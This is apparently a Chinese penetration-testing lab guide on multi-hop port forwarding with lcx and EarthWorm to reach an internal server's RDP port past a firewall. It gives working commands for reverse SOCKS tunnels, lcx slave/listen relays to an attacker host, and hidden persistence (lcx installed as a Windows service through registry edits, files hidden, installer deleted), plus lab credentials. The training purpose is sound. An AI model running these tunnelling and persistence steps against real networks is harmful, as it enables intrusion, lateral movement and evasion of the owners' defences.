---
title: "LCX 端口转发"
date: 2026-05-14T09:00:00+08:00
categories: ["渗透测试"]
tags: ["渗透测试", "隧道与转发"]
description: "通过使用lcx转发内网服务器的3389端口至本地端口1111，再由攻击机2-Windows使用lcx监听本地4444，同时使用lcx在门户网站1的服务器上做转发内网服务器的1111端口到攻击机2-Windows的3333。"
---

## 【实验目的】

通过使用lcx转发内网服务器的3389端口至本地端口1111，再由攻击机2-Windows使用lcx监听本地4444，同时使用lcx在门户网站1的服务器上做转发内网服务器的1111端口到攻击机2-Windows的3333端口，经过多层的端口转发，成功登录本地的4444端口连接远程内网服务器，了解并掌握端口转发在内网渗透过程的原理与使用。

## 【知识点】

端口转发

## 【实验原理】

lcx是一款强大的内网端口转发工具，用于将内网主机开放的内部端口映射到外网主机（有公网IP）任意端口。它是一款命令行工具，当然也可以在有权限的webshell下执行，正因如此lcx常被认为是一款黑客入侵工具，lcx在内网入侵渗透中起着重要的角色。lcx进行端口转发的原理就是使不同端口之间形成一个回路。它常用于外网连接内网3389端口。
Windows提供了两个小工具instsrv.exe和srvany.exe来把任何应用包装成windows服务。顾名思义instsrv(install service)是用来安装服务的，而srvany(service anything)包装任何服务的外壳。

## 【软件工具】

- 服务器：Windows Server 2008 1台；防火墙 1台；Centos 7 1台；Windows 10 2台；Windows 2016 1台；
- 交换机/路由：交换机 4台；路由器 1台；
- 软件：EarthWorm；Lcx；SocksCap64；instsrvsrvany

## 【实验拓扑】

![LCX 端口转发：【实验拓扑】 配图 1](/images/security/sec-9e61f71cfb99.webp)

## 【实验预期】

1.在内网服务器中使用LCX工具进行端口转发。
2.使用LCX工具在攻击机1-Windows开启监听模式。
3.使用LCX工具在门户网站1开启端口转发。
4.远程本地端口4444，成功登录并绕过防火墙限制。

## 【实验步骤】

### 1.前期准备工作

#### （1）登录攻击机2-Windows

单击上方菜单栏中的【环境申请】按钮启动实验拓扑，选择拓扑图中左下方的【攻击机2-Windows】，按右键，在弹出的菜单中选择【控制台】，登录【攻击机2-Windows】界面，如下图所示。

![LCX 端口转发：（1）登录攻击机2-Windows 配图 2](/images/security/sec-9e61f71cfb99.webp)

双击打开桌面【工具】文件夹，如下图所示。

![LCX 端口转发：（1）登录攻击机2-Windows 配图 3](/images/security/sec-eb2e975dec05.webp)

在此文件夹空白处，右键弹出菜单，单击选择【在此处打开命令提示符】，如下图所示。

![LCX 端口转发：（1）登录攻击机2-Windows 配图 4](/images/security/sec-b3e6193db724.webp)

#### （2）使用ew开启反向代理服务

弹出命令提示符窗口，输入以下命令并按回车，使用EarthWorm工具反向代理隧道，如下图所示。

```
ew -s rcsocks -l 1080 -e 8088
```

![LCX 端口转发：（2）使用ew开启反向代理服务 配图 5](/images/security/sec-9aa625ad85fe.webp)

> 注：由第八单元的8.1.1子任务，搭建EarthWorm工具反向代理隧道。

#### （3）使用ew连接服务端

在桌面中新建命令提示符，输入以下命令并按下回车，远程连接目标服务器的SSH，202.1.10.57服务器ssh用户名为【test】，密码为【Com.1234】。

```
ssh test@202.1.10.57
```

![LCX 端口转发：（3）使用ew连接服务端 配图 6](/images/security/sec-69a771be37c8.webp)

> 注：由第六单元的6.2子任务，利用SUID方式提权添加test用户为root权限，密码为Com.1234。

输入以下命令并按下回车，使用EarthWorm工具做socks代理连接攻击机2-Windows的端口8088，同时在另一个命令提示符窗口中显示【rssocks cmd_socket OK!】，如下图所示。

```
ew  -s rssocks -d 67.220.91.68 -e 8088
```

![LCX 端口转发：（3）使用ew连接服务端 配图 7](/images/security/sec-b47a569174e7.webp)

![LCX 端口转发：（3）使用ew连接服务端 配图 8](/images/security/sec-033726646b9c.webp)

#### （4）配置socks代理客户端并远程连接内网服务器

依次双击打开桌面【工具】→【SocksCap64-4.7】，并双击打开【SocksCap64.exe】代理客户端程序，弹出代理客户端程序窗口如下图所示。

![LCX 端口转发：（4）配置socks代理客户端并远程连接内网服务器 配图 9](/images/security/sec-55ffc173cb08.webp)

> 注：打开程序会慢些。

在代理客户端程序窗口中，双击代理按钮，进入代理配置界面，如下图所示。

![LCX 端口转发：（4）配置socks代理客户端并远程连接内网服务器 配图 10](/images/security/sec-f6892d0e296a.webp)

单击【+】按钮，弹出配置内容，如下图所示。

![LCX 端口转发：（4）配置socks代理客户端并远程连接内网服务器 配图 11](/images/security/sec-63d44c6cac6d.webp)

配置【代理地址】为127.0.0.1，【端口】配置为1080，【代理类型】配置为SOCKS5，配置完成后，单击【保存】按钮。

![LCX 端口转发：（4）配置socks代理客户端并远程连接内网服务器 配图 12](/images/security/sec-c61dc22c3939.webp)

双击桌面的【远程桌面连接】图标，打开远程桌面连接，单击下拉【显示选项(O)】按钮，如下图所示。

![LCX 端口转发：（4）配置socks代理客户端并远程连接内网服务器 配图 13](/images/security/sec-65cf6acdd773.webp)

![LCX 端口转发：（4）配置socks代理客户端并远程连接内网服务器 配图 14](/images/security/sec-08647aa360af.webp)

配置远程桌面连接的计算机地址【10.0.18.22】，配置用户名为【xiaowang@zhida.com】，并勾选【允许我保存凭据】，如下图所示。

![LCX 端口转发：（4）配置socks代理客户端并远程连接内网服务器 配图 15](/images/security/sec-daaba293db00.webp)

> 注：由第八单元的8.1.1子任务通过隧道代理横向渗透爆破出10.0.18.22的用户名和密码，用户名为【xiaowang@zhida.com】，密码为【Xw@A0107.】。

按下回车键，弹出窗口，填写密码为【Xw@A0107.】，如下图所示。

![LCX 端口转发：（4）配置socks代理客户端并远程连接内网服务器 配图 16](/images/security/sec-59c7f32d1baf.webp)

弹出窗口，等待连接，如下图所示。

![LCX 端口转发：（4）配置socks代理客户端并远程连接内网服务器 配图 17](/images/security/sec-48e1af957f99.webp)

弹出窗口，单击【是（Y）】按钮，并勾选【不再询问我是否连接到此计算机】进入远程桌面，如下图所示。

![LCX 端口转发：（4）配置socks代理客户端并远程连接内网服务器 配图 18](/images/security/sec-740b724722d9.webp)

### 2.在内网服务器中使用LCX工具进行端口转发

#### （1）复制LCX到远程目标的目录下

弹出远程目标的窗口桌面，打开桌面上的【此电脑】，在地址栏输入【%userprofile%\AppData】并按回车进入`C:\Users\xiaowang.ZHIDA\AppData`目录，如下图所示。（需提前关闭隐藏文件）

![LCX 端口转发：（1）复制LCX到远程目标的目录下 配图 19](/images/security/sec-4030da177df4.webp)

将攻击机1-Windows【工具】文件夹中的三个【lcx.exe】、【instsrv.exe】、【srvany.exe】程序复制到目标内网机器10.0.18.22的`C:\Users\xiaowang.ZHIDA\AppData`目录下，如下图所示。

![LCX 端口转发：（1）复制LCX到远程目标的目录下 配图 20](/images/security/sec-7aae903a01de.webp)

单击目标内网机器10.0.18.22的开始菜单按钮，如下图所示。

![LCX 端口转发：（1）复制LCX到远程目标的目录下 配图 21](/images/security/sec-bf7c47887bf7.webp)

直接输入cmd，弹出【命令提示符】图标，右键【命令提示符】图标并选择【以管理员身份运行】，如下图所示。

![LCX 端口转发：（1）复制LCX到远程目标的目录下 配图 22](/images/security/sec-fa1656313cd0.webp)

#### （2）安装lcx自启动服务

输入以下命令并按回车，使用Instsrv程序可以给系统安装名为【test】服务，并以Srvany程序以服务的方式运行，如下图所示。

```
C:\Users\xiaowang.ZHIDA\AppData\instsrv.exe test C:\Users\xiaowang.ZHIDA\AppData\srvany.exe
```

![LCX 端口转发：（2）安装lcx自启动服务 配图 23](/images/security/sec-6fb2087b0ba6.webp)

输入以下命令并按回车，使用attrib命令将【lcx.exe、srvany.exe】两个文件添加隐藏文件属性，并将【instsrv.exe】文件删除，如下图所示。

```
attrib +h  C:\Users\xiaowang.ZHIDA\AppData\srvany.exe
attrib +h  C:\Users\xiaowang.ZHIDA\AppData\lcx.exe
del C:\Users\xiaowang.ZHIDA\AppData\instsrv.exe
```

![LCX 端口转发：（2）安装lcx自启动服务 配图 24](/images/security/sec-f770630e5e0b.webp)

输入以下命令并按回车，使用reg命令添加`HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\test`该注册表test服务的【Parameters】项，如下图所示。

```
reg add HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\test\Parameters
```

![LCX 端口转发：（2）安装lcx自启动服务 配图 25](/images/security/sec-312e5a0fc1ec.webp)

输入以下命令并按回车，使用reg命令添加`reg add HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\test\Parameters`的Application的键，和值为lcx端口转发工具的绝对路径，如下图所示。

```
reg add HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\test\Parameters   /v Application /t REG_SZ /d "C:\Users\xiaowang.ZHIDA\AppData\lcx.exe"
```

![LCX 端口转发：（2）安装lcx自启动服务 配图 26](/images/security/sec-b0611d57fd83.webp)

> 注：Application值为你要作为服务运行的程序地址。
> srvany.exe和lcx.exe，必须是同级目录才能安装并启动自定义服务。

输入以下命令并按回车，使用reg命令添加`reg add HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\test\Parameters`的AppDirectory的键，和值为srvany.exe和lcx.exe的绝对路径，如下图所示。

```
reg add HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\test\Parameters   /v AppDirectory  /t REG_SZ /d 'C:\Users\xiaowang.ZHIDA\AppData\\'
```

![LCX 端口转发：（2）安装lcx自启动服务 配图 27](/images/security/sec-cf4c748daef9.webp)

> 注：AppDirectory值为你要作为服务运行的程序所在文件夹路径。

输入以下命令并按回车，使用reg命令添加`reg add HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\test\Parameters`的AppParameters的键，和值为服务的参数，而参数是使用lcx将本地端口3389转发至本地端口1111，如下图所示。

```
reg add HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\test\Parameters   /v AppParameters /t REG_SZ /d " -tran 1111 127.0.0.1 3389"
```

![LCX 端口转发：（2）安装lcx自启动服务 配图 28](/images/security/sec-6b2438295795.webp)

> 注：AppParameters值为你要作为服务运行的程序启动所需要的参数。

![LCX 端口转发：（2）安装lcx自启动服务 配图 29](/images/security/sec-5f8403dd773d.webp)

#### （3）使用lcx工具转发本地端口3389至本地端口1111

输入以下命令并按回车，使用sc命令启动test的服务，完成后关闭该远程窗口，如下图所示。

```
sc start test
```

![LCX 端口转发：（3）使用lcx工具转发本地端口3389至本地端口1111 配图 30](/images/security/sec-d9c334872be1.webp)

### 3.使用LCX工具在攻击机1-Windows开启监听模式

回到攻击机1-Windows界面，在【工具】文件夹，在此文件夹空白处，右键弹出菜单，单击选择【在此处打开命令提示符】，如下图所示。

![LCX 端口转发：3.使用LCX工具在攻击机1-Windows开启监听模式 配图 31](/images/security/sec-b3e6193db724.webp)

输入以下命令并按回车，使用lcx端口转发工具，监听本地端口4444，并由本地端口3333转发至4444，如下图所示。

```
lcx.exe –listen 4444 3333 
```

![LCX 端口转发：3.使用LCX工具在攻击机1-Windows开启监听模式 配图 32](/images/security/sec-2b2225c33083.webp)

### 4.使用LCX工具在门户网站1开启端口转发

再次双击打开桌面上的远程桌面，单击【连接】按钮，连接目标202.1.10.34服务器，如下图所示。

![LCX 端口转发：4.使用LCX工具在门户网站1开启端口转发 配图 33](/images/security/sec-b2903836949b.webp)

输入【test】的用户，密码为【Admin@123.】，如下图所示。

![LCX 端口转发：4.使用LCX工具在门户网站1开启端口转发 配图 34](/images/security/sec-b41d00d7ab1c.webp)

等待连接，如下图所示。

![LCX 端口转发：4.使用LCX工具在门户网站1开启端口转发 配图 35](/images/security/sec-6fc060ea31bf.webp)

进入远程桌面窗口，关闭服务器管理器窗口，复制【工具】文件夹的【lcx.exe】文件到目标远程的桌面，如下图所示。

![LCX 端口转发：4.使用LCX工具在门户网站1开启端口转发 配图 36](/images/security/sec-315ece7ebab7.webp)

输入命令并按回车，使用lcx端口转发工具由202.1.10.34服务器转发来自内网的10.0.18.22服务器的1111端口，转发至攻击机2-Windows的本地3333端口，完成后关闭远程窗口，如下图所示。

```
lcx.exe –slave 67.220.91.68 3333 10.0.18.22 1111
```

![LCX 端口转发：4.使用LCX工具在门户网站1开启端口转发 配图 37](/images/security/sec-ee6b4eebd12b.webp)

再次双击打开桌面上的远程桌面，单击【显示选项】按钮，如下图所示。

![LCX 端口转发：4.使用LCX工具在门户网站1开启端口转发 配图 38](/images/security/sec-08647aa360af.webp)

### 5.远程本地端口4444，成功登录并绕过防火墙限制

分别在计算机配置【127.0.0.1:4444】,用户名为【xiaowang@zhida.com】，完成后按回车，进入输入密码窗口，远程本地端口4444即远程目标内网10.0.18.22服务器，如下图所示。

![LCX 端口转发：5.远程本地端口4444，成功登录并绕过防火墙限制 配图 39](/images/security/sec-16c1efb27dd1.webp)

弹出密码窗口，输入【Xw@A0107.】并按回车，如下图所示。

![LCX 端口转发：5.远程本地端口4444，成功登录并绕过防火墙限制 配图 40](/images/security/sec-a1b0e7777d19.webp)

等待目标远程连接，如下图所示。

![LCX 端口转发：5.远程本地端口4444，成功登录并绕过防火墙限制 配图 41](/images/security/sec-fd7608d8eccd.webp)

弹出窗口后，单击【是】按钮，如下图所示。

![LCX 端口转发：5.远程本地端口4444，成功登录并绕过防火墙限制 配图 42](/images/security/sec-67e488a8fa33.webp)

弹出内网10.0.18.22服务器窗口界面，成功登录内网机器，绕过防火墙限制，如下图所示。

![LCX 端口转发：5.远程本地端口4444，成功登录并绕过防火墙限制 配图 43](/images/security/sec-9970fff832c2.webp)

## 【实验结论】

通过上述操作，使用lcx转发内网服务器的3389端口至本地端口1111，再由攻击机2-Windows使用lcx监听本地4444，同时使用lcx在门户网站1的服务器上做转发内网服务器的1111端口到攻击机2-Windows的3333端口，经过多层的端口转发，成功登录本地的4444端口连接远程内网服务器，了解并掌握端口转发在内网渗透过程的原理与使用，符合实验预期。
